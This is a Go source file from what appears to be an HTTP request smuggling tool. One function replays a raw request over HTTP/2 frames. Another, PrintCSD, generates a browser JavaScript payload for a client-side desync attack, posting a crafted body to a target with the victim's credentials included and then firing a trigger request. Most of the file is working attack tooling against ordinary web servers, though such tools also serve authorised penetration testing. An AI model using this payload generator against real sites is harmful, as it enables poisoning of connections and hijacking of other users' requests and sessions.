package lib

import (
	"bytes"
	"encoding/json"
	"fmt"
	"net/url"
	"os"
	"strings"

	"github.com/R0X4R/smuggler/pkg"
)

// SendH2Raw replays the -r request over HTTP/2 frames and prints the response.
func SendH2Raw(opts *pkg.Options) error {
	data, err := os.ReadFile(opts.RequestFile)
	if err != nil {
		return fmt.Errorf("read request file: %w", err)
	}
	msg, err := pkg.ParseRawMessage(data)
	if err != nil {
		return err
	}

	target, err := ParseTarget(opts.URL)
	if err != nil {
		return err
	}
	path := msg.Target
	if strings.Contains(path, "://") {
		if u, perr := url.Parse(path); perr == nil && u.RequestURI() != "" {
			path = u.RequestURI()
		}
	}
	if path == "" {
		path = "/"
	}
	if !strings.HasPrefix(path, "/") && path != "*" {
		path = "/" + path
	}

	target.HostHeader = msg.Host
	if opts.Host != "" {
		target.HostHeader = opts.Host
	}
	if target.HostHeader == "" {
		target.HostHeader = target.Host
	}

	headers := make([]pkg.Header, 0, len(msg.Headers))
	for _, h := range msg.Headers {
		name := strings.ToLower(h.Name)
		switch name {
		case "connection", "keep-alive", "proxy-connection", "upgrade":
			continue
		}
		headers = append(headers, pkg.Header{Name: name, Value: h.Value})
	}

	c, err := DialH2(target, timeoutSeconds(opts.Timeout), opts.Insecure)
	if err != nil {
		return err
	}
	defer c.Close()

	id, err := c.SendRequest(msg.Method, path, headers, msg.Body)
	if err != nil {
		return err
	}
	res := c.ReadStreams([]uint32{id})
	r := res[id]
	if r == nil || (r.Status == 0 && !r.Reset) {
		return fmt.Errorf("no HTTP/2 response on stream %d", id)
	}

	var b strings.Builder
	fmt.Fprintf(&b, "HTTP/2 %d\r\n", r.Status)
	for _, f := range r.Fields {
		fmt.Fprintf(&b, "%s: %s\r\n", f.Name, f.Value)
	}
	b.WriteString("\r\n")
	os.Stdout.WriteString(b.String())
	if len(r.Body) > 0 {
		os.Stdout.Write(r.Body)
		if !bytes.HasSuffix(r.Body, []byte("\n")) {
			fmt.Println()
		}
	}
	return nil
}

// PrintCSD writes a browser snippet for a client-side desync using the -r file as the outer body.
func PrintCSD(opts *pkg.Options) error {
	data, err := os.ReadFile(opts.RequestFile)
	if err != nil {
		return fmt.Errorf("read request file: %w", err)
	}
	body := string(normalizeNewlines(data))

	outer := strings.TrimSpace(opts.CSD)
	if outer == "" {
		return fmt.Errorf("-csd needs a target URL")
	}
	trigger := strings.TrimSpace(opts.CSDTrigger)
	if trigger == "" {
		if u, perr := url.Parse(outer); perr == nil && u.Scheme != "" && u.Host != "" {
			trigger = u.Scheme + "://" + u.Host + "/"
		} else {
			trigger = outer
		}
	}

	snippet := fmt.Sprintf(`const target = %s;
const trigger = %s;
const body = %s;
fetch(target, {
  method: "POST",
  body: body,
  mode: "cors",
  credentials: "include",
}).catch(() => {
  fetch(trigger, { mode: "no-cors", credentials: "include" });
});
`, jsString(outer), jsString(trigger), jsString(body))
	_, err = os.Stdout.WriteString(snippet)
	return err
}

func jsString(s string) string {
	var buf bytes.Buffer
	enc := json.NewEncoder(&buf)
	enc.SetEscapeHTML(false)
	_ = enc.Encode(s)
	return strings.TrimRight(buf.String(), "\n")
}
